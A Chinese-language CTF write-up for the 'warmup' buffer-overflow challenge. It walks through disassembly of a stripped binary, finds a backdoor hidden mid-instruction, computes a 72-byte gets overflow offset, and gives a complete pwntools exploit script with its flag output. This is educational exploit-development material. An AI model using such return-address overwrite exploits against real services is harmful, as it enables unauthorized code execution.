# 阶段 A 第 4 题 `warmup` 笔记

> 做题日期：2026-12-03
> 文件：`warmup`（ELF 64-bit，**stripped**，无符号表）
> flag：`CTF2{957b4822-bab8-4b77-8986-c7d496d1e2ef}`

---

## 一、题目信息

```
Arch:    amd64-64-little
RELRO:   Partial RELRO
Stack:   No canary found
NX:      NX enabled on new kernels
PIE:     No PIE (0x400000)
Stack:   Executable          ← 栈可执行（本题用不上）
RWX:     Has RWX segments     ← 同上，是编译参数遗留
Stripped: 无符号表 → nm 直接失效
```

**注意**：`Stack: Executable` **不等于**要写 shellcode。
**判断依据永远是「有没有现成的后门」，而不是「栈能不能执行」。**

---

## 二、程序行为

```
$ ./warmup
-Warm Up-
WOW:0x40060d
```

**它把一个数字 `0x40060d` 打印出来了。**

这个数字是怎么来的？反汇编那段代码：

```asm
40064d: lea    -0x80(%rbp),%rax
400651: mov    $0x40060d,%edx      ← 第 3 个参数 = 0x40060d
400656: mov    $0x400751,%esi      ← 格式串
40065b: mov    %rax,%rdi           ← 第 1 个参数 = buf
400663: call   sprintf@plt         ← sprintf(buf, 格式串, 0x40060d)
400668: lea    -0x80(%rbp),%rax
40066c: mov    $0x9,%edx
400671: mov    %rax,%rsi
400674: mov    $0x1,%edi
400679: call   write@plt           ← write(1, buf, 9)
```

**它只是把 `0x40060d` 当作 `%x` 的数据格式化进字符串。**

**但出题人特意选了这个常量 —— 因为它是后门函数的入口地址。**

---

## 三、找到后门（关键一步）

### 问题：objdump 里看不到 `0x40060d`

```asm
40060c: ff 55 48    call *0x48(%rbp)
```

**这条指令占 `40060c`、`40060d`、`40060e` 三个字节，所以 `0x40060d` 被"吃进"了这条指令，不会单独成行。**

**objdump 是线性扫描（一条接一条解码），所以看不到指令中间。**

### 解法：用 gdb 从指定地址反汇编

```bash
gdb -q ./warmup -ex "x/6i 0x40060d" -ex quit
```

```
0x40060d: push   %rbp
0x40060e: mov    %rsp,%rbp
0x400611: mov    $0x400734,%edi
0x400616: call   0x4004d0 <system@plt>
0x40061b: pop    %rbp
0x40061c: ret
```

**翻译成 C：**

```c
void backdoor(void)
{
    system(0x400734);
}
```

### 那个字符串是什么

```bash
gdb -q ./warmup -ex "x/s 0x400734" -ex quit
```

```
0x400734:  "cat flag.txt"
```

**后门 = `system("cat flag.txt")` —— 跳进去 flag 自己就出来，不需要 shell。**

---

## 四、偏移：一个函数里有两个缓冲区

**完整反汇编（`0x40061d` 开始的函数）：**

```asm
40061d: push   %rbp
40061e: mov    %rsp,%rbp
400621: add    $0xffffffffffffff80,%rsp   ← 栈帧 0x80 = 128
400625: mov    $0xa,%edx
40062a: mov    $0x400741,%esi
40062f: mov    $0x1,%edi
400634: call   write@plt                   ← 打印 "-Warm Up-"
400639: mov    $0x4,%edx
40063e: mov    $0x40074c,%esi
400643: mov    $0x1,%edi
400648: call   write@plt                   ← 打印 "WOW:"

40064d: lea    -0x80(%rbp),%rax            ← 缓冲区 A：rbp-128
400651: mov    $0x40060d,%edx
400656: mov    $0x400751,%esi
40065b: mov    %rax,%rdi
400663: call   sprintf@plt                 ← ★ A 给 sprintf（输出）

400668: lea    -0x80(%rbp),%rax
40066c: mov    $0x9,%edx
400671: mov    %rax,%rsi
400674: mov    $0x1,%edi
400679: call   write@plt                   ← 打印 A 的内容

40067e: mov    $0x1,%edx
400683: mov    $0x400755,%esi
400688: mov    $0x1,%edi
40068d: call   write@plt                   ← 打印换行

400692: lea    -0x40(%rbp),%rax            ← ★★ 缓冲区 B：rbp-64
400696: mov    %rax,%rdi
400699: mov    $0x0,%eax
40069e: call   gets@plt                    ← ★★ B 给 gets（输入）= 溢出点

4006a3: leave
4006a4: ret
```

### 两个缓冲区的区别

| 缓冲区 | 位置 | 喂给谁 | 用途 |
|---|---|---|---|
| A | `rbp-0x80` | `sprintf` / `write` | **输出**字符串 |
| **B** | **`rbp-0x40`** | **`gets`** | **输入 → 溢出点** |

**偏移 = 0x40 + 8 = 64 + 8 = 72**

**（我一开始用了 A 的 0x80 算成 136，是错的 —— 写 136 个 A 会把返回地址本身也覆盖掉，于是 `ret` 跳到 `0x4141414141414141`，`dumped core`。）**

### 判断规则

> **一个函数里有多个 `lea -X(%rbp)` 时，往下看几行：**
> **哪个被传给了 `gets` / `read` / `scanf`，那个才是溢出点。**

---

## 五、payload

```python
payload = b"A" * 72 + p64(0x40061c) + p64(0x40060d)
```

```
高地址
  ┌─────────────────┐
  │  0x40060d       │ ← backdoor 入口
  ├─────────────────┤
  │  0x40061c       │ ← 对齐垫子（一条 ret）
  ├─────────────────┤
  │  A × 72         │ ← 64 (buf) + 8 (saved rbp)
  └─────────────────┘
低地址
```

**`0x40061c` 就是 backdoor 函数末尾那条 `ret`（`c3`），现成可用的垫子。**

---

## 六、完整脚本

```python
from pwn import *

HOST = "平台给的地址"

p = remote(HOST, 9999, ssl=True, sni=HOST)

payload = b"A" * 72 + p64(0x40061c) + p64(0x40060d)
print("长度 =", len(payload))        # 88

p.sendline(payload)
print(p.recvall(timeout=3).decode(errors="replace"))
```

**输出：**

```
-Warm Up-
WOW:0x40060d
CTF2{957b4822-bab8-4b77-8986-c7d496d1e2ef}
timeout: the monitored command dumped core
```

---

## 七、为什么最后还会崩

```
backdoor → system("cat flag.txt") → 打印 flag  ✅
              ↓
       pop rbp; ret → 弹出垃圾地址 → SIGSEGV
```

**后门跑完要返回，但栈上的返回地址已经是垃圾，所以必崩。**

> **判断成功看「flag 有没有出来」，不看「程序有没有崩溃」。**

---

## 八、这题的四个新知识点

**① 一个函数可能有多个缓冲区**

栈帧 128 字节，但 `gets` 只用其中 64 字节那部分。**栈帧大小 ≠ 某个缓冲区的偏移。**

**② 地址可以藏在指令中间**

objdump 线性扫描会跳过它。**找不到某个地址时用：**

```bash
gdb -q ./程序 -ex "x/6i 0x地址" -ex quit
```

**③ 后门不一定是 shell**

`system("cat flag.txt")` 比给 shell 更省事 —— 跳进去 flag 直接输出。

**④ 崩溃 ≠ 失败**

---

## 九、三行总结

```
考点：gets 无长度检查，覆盖返回地址跳到后门执行 system("cat flag.txt")
卡在哪：把输出缓冲区(rbp-0x80)当成输入缓冲区，偏移算成 136 而不是 72
怎么想通：往下看 lea 喂给谁 —— 喂给 gets 的那个才是溢出点
```

---

## 十、与前几题的对比

| | 01 | 03 | 04 (本题) |
|---|---|---|---|
| 输入函数 | `strcpy` | `read` | **`gets`** |
| 缓冲区 | 18（实占 32） | 128 | **64** |
| 偏移 | 40 | 136 | **72** |
| 后门 | `get_flag()` | `callsystem()` | **`backdoor()`** |
| 地址来源 | `nm` 直接看 | `nm` 直接看 | **程序打印出来** |
| 特殊点 | — | — | **stripped + 两缓冲区 + 指令错位** |
